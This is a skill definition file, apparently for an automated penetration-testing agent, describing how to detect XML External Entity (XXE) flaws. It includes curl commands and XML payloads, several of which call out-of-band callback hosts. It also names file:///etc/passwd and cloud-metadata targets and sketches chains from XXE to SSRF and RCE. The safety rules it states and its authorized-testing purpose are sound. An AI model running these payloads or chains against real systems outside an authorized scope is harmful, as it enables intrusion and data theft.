---
skill_id: skill.family.xxe
name: XML External Entity (XXE)
version: 1.1.0
category: vulnerability_testing
family_id: xxe
phase_ids:
- P10
- P12
- P13
- P16
status: approved
supported_target_types:
- url
- subdomain
- domain
risk_level: high
noise_level: medium
requires_authorization: true
required_tools:
- nuclei-xxe
optional_tools:
- wapiti
- interactsh-client
fallback_tools:
- wapiti
- interactsh-client
evidence_required:
- request_response_pair
- validation_signal
- oob_callback
exit_criteria:
  minimum_tools_attempted: 1
  minimum_evidence_items: 1
  validator_required: true
retry_policy:
  max_attempts: 2
  change_payload_on_retry: true
attack_chain_opportunities: []
allowed_execution_modes:
- safe_validation
- controlled_pentest
safety_rules:
  destructive_payloads_allowed: false
  scope_guard_required: true
legacy_skill_ids:
- skill.vuln.xxe
aliases:
- xxe
- xml external entity
- xml entity expansion
- xml bomb
source_report_ids: []
changelog:
- version: 1.0.0
  date: '2026-11-24'
  change: Unificação na família canônica xxe (skill.family.*), derivada de test_families.py
  requires_human_review: false
---
# Objective

XML External Entity (XXE) — Resolução de entidade externa via callback OOB ou leitura de arquivo de teste.

Família canônica `xxe` (registro: `backend/app/services/test_families.py`).
IDs legados que creditam esta família: `skill.vuln.xxe`.

# When To Use

- Fase(s) primária(s): P10
- Fases relacionadas: P10, P12, P13, P16
- Gatilhos/aliases: xxe, xml external entity, xml entity expansion, xml bomb

# Preconditions

- Superfície correspondente descoberta nas fases de recon (P01–P09)
- Autorização de teste ativo conforme `safety_rules`
- Ferramentas da família disponíveis no runner: `nuclei-xxe`

# Execution Strategy

1. OOB primeiro: entidade externa para interactsh — prova sem ler arquivo
2. content-type switching: endpoint JSON pode aceitar text/xml com mesmo parser

# Tool Mapping

| Tool | Purpose | When |
|------|---------|------|
| nuclei-xxe | templates XXE | stage 1 |
| interactsh-client | OOB para blind XXE | stage 2 |

# Payload Candidates

- `<!DOCTYPE x [<!ENTITY e SYSTEM "http://OOB/x">]>`
- `<!ENTITY % p SYSTEM "http://OOB/dtd">`

# Expected Evidence

| Evidence Type | Description | Required |
|--------------|-------------|---------|
- strong: callback OOB do parser XML
- strong: conteúdo de arquivo de teste refletido
- weak: erro de parser XML genérico

Política de evidência: xxe: erro de parser sozinho = candidate

# Validation Logic

- **Sinal de confirmação**: Resolução de entidade externa via callback OOB ou leitura de arquivo de teste.
- **Método seguro**: Prova via OOB — sem ler arquivos sensíveis.
- **Ferramentas de confirmação**: `nuclei-xxe`, `interactsh-client`

Status: `validated` somente com o sinal forte; evidência fraca = `candidate`;
ausência de superfície = `not_applicable` (nunca silêncio).

# Retry Strategy

- Tentativa 1: ferramenta primária da família
- Tentativa 2: fallback com encoding/payload alternativo (ver pack operacional)

# Post-Execution Updates

```json
{
  "cross_phase_memory.xxe": ["<achados da família>"],
  "phase_ledger.<fase>.status": "completed|partial|blocked",
  "family": "xxe"
}
```

# Changelog

### 1.1.0
- Consolidado o conteúdo detalhado das skills legadas (skill.vuln.xxe) nesta família.

### 1.0.0
- Source: unificação de nomenclatura (skill.family.*) — registro canônico de famílias
- Approved by: platform
- Approved at: 2026-11-24T00:00:00Z

## Técnicas Detalhadas (Consolidado das Skills Legadas)

### skill.vuln.xxe — XXE Risk Validation

> Fonte: `skills/vulnerability_testing/xxe.md` (superseded_by skill.family.xxe)

### Objective

Validate XML External Entity (XXE) risk with safe parser-behavior checks. XXE occurs when an XML parser processes external entity references in attacker-controlled XML. Vectors include file read (`file:///etc/passwd`), SSRF (`http://169.254.169.254/`), and blind OOB data exfiltration. Evidence collection uses benign parser behavior markers only — no file reads or real data exfiltration.

### When To Use

Use when reports or memory mention:
- XML upload endpoints (imports, exports, configuration)
- SOAP web services
- SAML authentication requests
- SVG file upload (SVG is XML)
- DOCX, XLSX, PPTX upload (Office Open XML format = ZIP of XML files)
- XMP metadata in JPEG/PNG files
- XML-based configuration parsers
- REST APIs that accept `Content-Type: application/xml` or `text/xml`

### Preconditions

- XML parser endpoint is in scope.
- Payload is non-destructive and does not read local files.
- OOB validation is explicitly authorized if used.
- File upload endpoints require test files only.

### Offensive Reasoning

- O que essa descoberta pode permitir? File read, SSRF or parser denial of service.
- Isso pode gerar pivo? Yes, XXE can chain into SSRF or sensitive file exposure.
- Isso pode expor credenciais? Potentially (`/etc/passwd`, `/proc/self/environ`), but file exfiltration is blocked by policy.
- Isso pode aumentar superficie? Yes, it reveals unsafe XML parser configuration.
- Isso pode virar attack path? Yes, with SSRF/file-read approval and strong evidence.

Common HackerOne XXE patterns (TOPXXE):
- **File upload XXE**: SVG/DOCX/XLSX/XMP upload — parser processes embedded XXE entity.
- **SOAP XXE**: XML POST body to SOAP endpoint with external entity.
- **SAML XXE**: XML SAML assertion with external entity in the SAMLResponse parameter.
- **OOB XXE**: Blind XXE uses DNS/HTTP callback to confirm entity processing even when output isn't reflected.
- **Local DTD abuse**: Use known local DTD files to construct error-based XXE when external DTDs are blocked.
- **WebDAV XXE**: PROPFIND/PROPPATCH requests with XML body.

### Execution Strategy

**HOW to identify XML sinks:**
```bash
### Check if endpoint accepts XML Content-Type
curl -s -X POST https://target.com/api/import \
  -H "Content-Type: application/xml" \
  -d '<?xml version="1.0"?><root><test>marker1337</test></root>' \
  | grep "marker1337"
### If response reflects marker1337: XML is parsed and reflected
```

**Payload 1: Safe internal entity marker (no external access)**
```bash
### This checks if entities are processed without accessing external resources
curl -s -X POST https://target.com/api/xml \
  -H "Content-Type: application/xml" \
  -d '<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE test [
  <!ENTITY xxetest "XXETEST_MARKER_1337">
]>
<root><test>&xxetest;</test></root>' \
  | grep "XXETEST_MARKER_1337"
### If XXETEST_MARKER_1337 appears in response: entity expansion is active
### This is a safe in-band marker — no external access, no file reads
```

**Payload 2: Billion Laughs DoS marker (check only — do not send to production)**
```xml
<!-- Document only — identifies if recursive entity expansion could DoS the server -->
<!-- DO NOT send to production systems without explicit DoS testing authorization -->
```

**Payload 3: OOB callback (authorized only)**
```bash
### Only when OOB testing is explicitly authorized
### Generate interactsh host first: interactsh-client
OOB_HOST="YOURHOST.interact.sh"

curl -s -X POST https://target.com/api/xml \
  -H "Content-Type: application/xml" \
  -d "<?xml version=\"1.0\" encoding=\"UTF-8\"?>
<!DOCTYPE test [
  <!ENTITY % xxe SYSTEM \"http://${OOB_HOST}/xxe-test\">
  %xxe;
]>
<root><test>check</test></root>" \
  -w "\n--- STATUS: %{http_code} ---\n"
### Wait for interactsh callback — DNS + HTTP hit confirms external entity resolution
```

**Payload 4: SVG file upload XXE**
```bash
### Create a safe SVG XXE test file
cat > /tmp/xxe_test.svg << 'EOF'
<?xml version="1.0" standalone="yes"?>
<!DOCTYPE svg [
  <!ENTITY xxetest "SAFE_MARKER_SVG_1337">
]>
<svg xmlns="http://www.w3.org/2000/svg" width="100" height="100">
  <text>&xxetest;</text>
</svg>
EOF

### Upload the SVG
curl -s -X POST https://target.com/api/upload \
  -F "file=@/tmp/xxe_test.svg;type=image/svg+xml" \
  | grep "SAFE_MARKER_SVG_1337"
```

**Payload 5: DOCX XXE (Office Open XML)**
```bash
### DOCX is a ZIP file containing XML — inject XXE into word/document.xml
mkdir -p /tmp/docx_xxe/word
cat > /tmp/docx_xxe/word/document.xml << 'EOF'
<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<!DOCTYPE doc [
  <!ENTITY xxetest "DOCX_MARKER_1337">
]>
<w:document xmlns:wpc="..." xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">
<w:body><w:p><w:r><w:t>&xxetest;</w:t></w:r></w:p></w:body>
</w:document>
EOF
### Zip and upload (requires proper DOCX structure for real tests)
```

**Payload 6: SAML XXE**
```bash
### If the application accepts SAML, test the SAMLResponse parameter
### Construct a minimal SAML XML with XXE entity
### Only in authorized scope — SAML testing affects authentication
```

**Negative control: well-formed XML without entities**
```bash
curl -s -X POST https://target.com/api/xml \
  -H "Content-Type: application/xml" \
  -d '<?xml version="1.0"?><root><test>baseline_no_entity</test></root>' \
  -w "\n--- STATUS: %{http_code} ---\n" | tee xxe_negative_control.txt
```

### Tool Mapping

- curl: XML request/response capture.
- nuclei: optional safe XXE template validation.
- interactsh: optional OOB callback when explicitly authorized.
- manual_http_probe: fallback for complex XML workflows (SAML, SOAP with WS-Security).

### Payload Candidates

Safe in-band markers (no external access):
```xml
<!-- Internal entity expansion test -->
<!DOCTYPE test [<!ENTITY x "MARKER_1337">]>
<root>&x;</root>

<!-- Parameter entity test -->
<!DOCTYPE test [<!ENTITY % x "MARKER_1337"> %x;]>
```

OOB markers (authorized only):
```xml
<!-- External DTD via HTTP -->
<!DOCTYPE test [<!ENTITY % xxe SYSTEM "http://OOB_HOST/xxe"> %xxe;]>

<!-- External DTD via DNS-only -->
<!DOCTYPE test [<!ENTITY % xxe SYSTEM "http://OOB_HOST/"> %xxe;]>
```

Protocol variants:
```
file:///etc/passwd         (only for human-reviewed file-read test)
http://169.254.169.254/    (only for human-reviewed SSRF test)
dict://OOB_HOST/           (for alternative protocol test)
```

### MCP Execution Requirements

Compile a Tool Plan for `curl` via MCP. Expected evidence must include baseline XML, safe entity marker payload and parser behavior delta. All payloads must be benign internal entities unless OOB is explicitly authorized.

### Expected Evidence

For each XXE test:

- `baseline_request_response`: valid XML without entities, parser accepts normally.
- `entity_marker_payload`: exact XML with safe entity (`<!ENTITY xxetest "MARKER">`).
- `entity_marker_response`: parser response — does `MARKER` appear in the output?
- `parser_error_delta`: if entity doesn't appear, does the parser emit an entity-specific error vs a syntax error?
- `oob_callback_log`: interactsh log entry showing DNS/HTTP hit (authorized OOB only).
- `delivery_vector`: how the XML reached the parser (POST body, file upload, SAML param, etc.).
- `file_exfiltration_statement`: explicit statement that file reads were NOT attempted.

**HOW to confirm entity processing:**
- `MARKER_1337` appears in the response body → in-band entity expansion confirmed.
- OOB: interactsh shows DNS lookup for `OOB_HOST.interact.sh` → blind XXE confirmed.
- Parser returns an error like "entity not declared" or "entity reference not allowed" → entity processing is active but externals are blocked (partial finding).
- Generic 400/500 with no entity-specific message → parser may not process XML or error is unrelated.

### Validation Logic

**HOW to validate — step by step:**

1. **Confirm XML is parsed**: baseline well-formed XML returns 200 and expected output.
2. **Send internal entity marker**: `<!ENTITY xxetest "MARKER_1337">` with `&xxetest;` in body.
3. **Check response**: If `MARKER_1337` appears → entity expansion active.
4. **For OOB (authorized)**: Send external entity pointing to interactsh; wait for callback.
5. **Run negative control**: Malformed XML (invalid without entities) to confirm parser error behavior baseline.

Status decisions:
- `validated`: Internal entity marker reflected in response (in-band) OR OOB callback received (blind). External entity resolution confirmed.
- `partial`: Parser error is entity-specific ("entity not allowed") suggesting processing but blocked; or internal entities work but external are blocked (partial hardening).
- `inconclusive`: Parser returns generic 400/500 on all XML variants; no entity-specific behavior observable.
- `blocked`: OOB testing not authorized; file-read escalation not permitted; no XML endpoint found.

**FALSE POSITIVE**: Generic XML parse error is NOT XXE evidence. The parser must show entity expansion (reflection of marker, OOB callback, or entity-specific error) to indicate a vulnerability.

### Retry Strategy

Retry with content type, encoding or XML wrapper variations:
- Try `Content-Type: text/xml` if `application/xml` fails.
- Try `Content-Type: application/xhtml+xml`.
- Try encoding the payload in UTF-16.
- For file uploads, try SVG if DOCX upload fails.
- Do not escalate to file reads automatically.

#### reddelexc Techniques (2.1.0)

##### XMP Metadata XXE in JPEG Images
JPEG files contain an XMP metadata segment which is valid XML — parsers that extract EXIF/XMP data can be vulnerable:
```xml
<!-- Embed in JPEG XMP segment (Exiftool: exiftool -XMP:All= -overwrite_original img.jpg) -->
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://CALLBACK.oast.fun/xxe-xmp">]>
<rdf:RDF xmlns:rdf="http://www.w3.org/1999/02/22-rdf-syntax-ns#">
  <rdf:Description>&xxe;</rdf:Description>
</rdf:RDF>
```
Upload as profile avatar. Monitor OOB callback.

##### WebDAV PROPFIND/PROPPATCH XXE
WebDAV endpoints (`/webdav/`, `/dav/`, storage APIs with WebDAV support):
```bash
curl -X PROPFIND 'https://target.com/webdav/upload/'   -H 'Content-Type: application/xml'   -d '<?xml version="1.0"?><!DOCTYPE a [<!ENTITY b SYSTEM "http://CALLBACK.oast.fun">]><D:propfind xmlns:D="DAV:">&b;</D:propfind>'
```

##### Phone Call IVR → XXE (Valve emblem editor pattern)
Some telephony/IVR systems parse XML-based VXML/SSML. Submit XML via call flow designer or speech API.

##### XXE → LFI → SSRF Chain (Valve emblem editor $25k)
1. XXE reads local PHP config: `file:///var/www/html/config.php` → finds Redis/DB connection string.
2. Use connection string for internal SSRF to reach Redis/DB.
3. Combine: XXE → LFI → SSRF → internal network access.

##### XXE → PHP Unserialization → RCE
1. XXE reads a PHP session file or serialized object from disk.
2. Inject malicious serialized object into the session store.
3. Trigger PHP `unserialize()` to execute gadget chain → RCE.

### Chaining Opportunities

- XXE → SSRF (external entity pointing to internal metadata endpoint).
- XXE → file read risk review (needs explicit authorization).
- SVG XXE → stored XXE (image processed later, async parsing).
- SAML XXE → authentication bypass potential.
- Parser hardening gap → document for remediation.

### False Positive Controls

- Include baseline XML response (well-formed, no entities).
- Include disabled/invalid entity negative control.
- Do not count generic XML syntax errors as XXE evidence.
- Confirm the specific entity marker appears in the response (not a coincidence).

### Post-Execution Updates

Update parser-risk memory, hypotheses and human review queue.

#### Changelog

##### 2.1.0
- Source: reddelexc/hackerone-reports
- Change type: technique_enrichment
- Added: XMP JPEG metadata XXE, WebDAV XXE, IVR/VXML XXE, XXE→LFI→SSRF chain, XXE→PHP unserialization→RCE from reddelexc TOPXXE.
- Approved by: human_review
- Approved at: 2026-05-25T00:00:00Z

##### 2.0.0
- Source: hackerone-tops-reports-2026-05-20
- Change type: major_improvement
- Added learning: SVG/DOCX/XLSX/SAML delivery vectors, OOB XXE methodology, internal entity marker technique, local DTD abuse pattern from TOPXXE.
- Added: exact XML payload examples, curl commands, HOW to confirm entity processing vs generic parser error, SVG and DOCX test files.
- Approved by: human_review
- Approved at: 2026-05-20T00:00:00Z

##### 1.0.0
- Source: gist-risk-coverage-2026-05-20
- Change type: initial_skill
- Approved by: human_review
- Approved at: 2026-05-20T00:00:00Z
